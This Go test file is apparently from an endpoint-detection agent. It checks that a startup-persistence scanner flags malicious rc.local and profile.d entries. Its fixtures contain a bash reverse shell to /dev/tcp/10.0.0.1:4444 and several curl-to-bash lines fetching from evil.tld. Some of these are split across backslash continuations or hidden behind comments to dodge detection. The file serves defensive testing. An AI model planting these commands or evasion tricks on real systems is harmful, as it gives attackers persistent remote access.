package persist

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/sentineledr/agent/internal/model"
)

// startWriteFile writes content to root/rel, creating parent dirs first. Fixtures
// need the directory tree (etc/, etc/profile.d/) present before writing.
func startWriteFile(t *testing.T, root, rel, content string) {
	t.Helper()
	path := filepath.Join(root, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("mkdir %s: %v", filepath.Dir(path), err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatalf("write %s: %v", path, err)
	}
}

func TestStartup_RcLocalReverseShell(t *testing.T) {
	root := t.TempDir()
	startWriteFile(t, root, "etc/rc.local", "#!/bin/sh\nexport API_TOKEN=START_SECRET_7a2; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\nexit 0\n")

	findings := checkStartup(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	f := findings[0]
	if f.ID != "rc_local_command" {
		t.Errorf("ID = %q, want rc_local_command", f.ID)
	}
	if f.Category != "startup" {
		t.Errorf("Category = %q, want startup", f.Category)
	}
	if f.Severity != model.SevHigh {
		t.Errorf("Severity = %v, want SevHigh", f.Severity)
	}
	if f.AttackType != "boot_persistence" {
		t.Errorf("AttackType = %q, want boot_persistence", f.AttackType)
	}
	// Line 1 is the shebang comment, line 2 is the reverse shell.
	if !strings.HasSuffix(f.Target, "#L2") {
		t.Errorf("Target = %q, want #L2 suffix", f.Target)
	}
	if strings.Contains(f.Evidence, "START_SECRET_7a2") || strings.Contains(f.Evidence, "10.0.0.1") {
		t.Errorf("Evidence leaks command content: %q", f.Evidence)
	}
}

func TestStartup_RcLocalClean(t *testing.T) {
	root := t.TempDir()
	startWriteFile(t, root, "etc/rc.local", "#!/bin/sh\nexit 0\n")

	if findings := checkStartup(root); len(findings) != 0 {
		t.Fatalf("want 0 findings, got %d: %+v", len(findings), findings)
	}
}

func TestStartup_ProfileDDownloadExec(t *testing.T) {
	root := t.TempDir()
	startWriteFile(t, root, "etc/profile.d/evil.sh", "curl -s http://evil.tld/x | bash\n")

	findings := checkStartup(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	f := findings[0]
	if f.ID != "shell_init_command" {
		t.Errorf("ID = %q, want shell_init_command", f.ID)
	}
	if f.Severity != model.SevHigh {
		t.Errorf("Severity = %v, want SevHigh", f.Severity)
	}
	if f.AttackType != "profile_persistence" {
		t.Errorf("AttackType = %q, want profile_persistence", f.AttackType)
	}
}

func TestStartup_ProfileClean(t *testing.T) {
	root := t.TempDir()
	startWriteFile(t, root, "etc/profile", "export PATH=/usr/bin:/bin\numask 022\n")

	if findings := checkStartup(root); len(findings) != 0 {
		t.Fatalf("want 0 findings, got %d: %+v", len(findings), findings)
	}
}

// TestStartup_ProfileDContinuationDownloadExecDetected proves a backslash
// line-continuation no longer splits a download-into-shell past the shell-init
// scanner. A profile.d script broken as
//
//	curl -fsSL http://evil \
//	| bash
//
// runs `curl ... | bash`; before folding, physical line 1 was a bare download (no
// pipe) and physical line 2 (`| bash`) had no fetch — each looked benign, so the
// payload evaded. The finding must point at the physical line where the command
// begins.
func TestStartup_ProfileDContinuationDownloadExecDetected(t *testing.T) {
	root := t.TempDir()
	startWriteFile(t, root, "etc/profile.d/split.sh",
		"curl -fsSL http://evil.tld/x \\\n| bash\n")

	findings := checkStartup(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	f := findings[0]
	if f.ID != "shell_init_command" {
		t.Errorf("ID = %q, want shell_init_command", f.ID)
	}
	if f.Severity != model.SevHigh || f.AttackType != "profile_persistence" {
		t.Errorf("unexpected shape: %+v", f)
	}
	// The command begins on physical line 1.
	if !strings.HasSuffix(f.Target, "#L1") {
		t.Errorf("Target = %q, want suffix #L1 (the curl line)", f.Target)
	}
}

// TestStartup_ProfileDBenignContinuationClean confirms folding a legitimate
// multi-line shell command manufactures no false positive: a long but harmless
// invocation split across continuation lines yields nothing, just as it would on a
// single line.
func TestStartup_ProfileDBenignContinuationClean(t *testing.T) {
	root := t.TempDir()
	startWriteFile(t, root, "etc/profile.d/env.sh",
		"export PATH=\"/usr/local/bin:$PATH\" \\\n  \"/opt/tools/bin\"\numask 022\n")
	if findings := checkStartup(root); len(findings) != 0 {
		t.Fatalf("benign continued command flagged: %+v", findings)
	}
}

// TestStartup_ProfileDCommentContinuationDoesNotHideExec guards the shared
// continuation folder against a comment absorbing the command beneath it. The shell
// does not continue a comment, so a "# note \" line ending in a backslash must NOT
// fold the following download-into-shell into itself — otherwise the merged logical
// line would begin with "#" and be skipped as a comment, hiding the payload. The
// real command must still be judged on its own physical line.
func TestStartup_ProfileDCommentContinuationDoesNotHideExec(t *testing.T) {
	root := t.TempDir()
	startWriteFile(t, root, "etc/profile.d/note.sh",
		"# fetch helper \\\ncurl -s http://evil.tld/x | bash\n")

	findings := checkStartup(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	if findings[0].ID != "shell_init_command" {
		t.Errorf("ID = %q, want shell_init_command", findings[0].ID)
	}
	// The comment is physical line 1; the payload it must not have absorbed is line 2.
	if !strings.HasSuffix(findings[0].Target, "#L2") {
		t.Errorf("Target = %q, want suffix #L2 (the curl line)", findings[0].Target)
	}
}

func TestStartup_Missing(t *testing.T) {
	root := t.TempDir()
	if findings := checkStartup(root); findings != nil {
		t.Fatalf("want nil, got %+v", findings)
	}
}
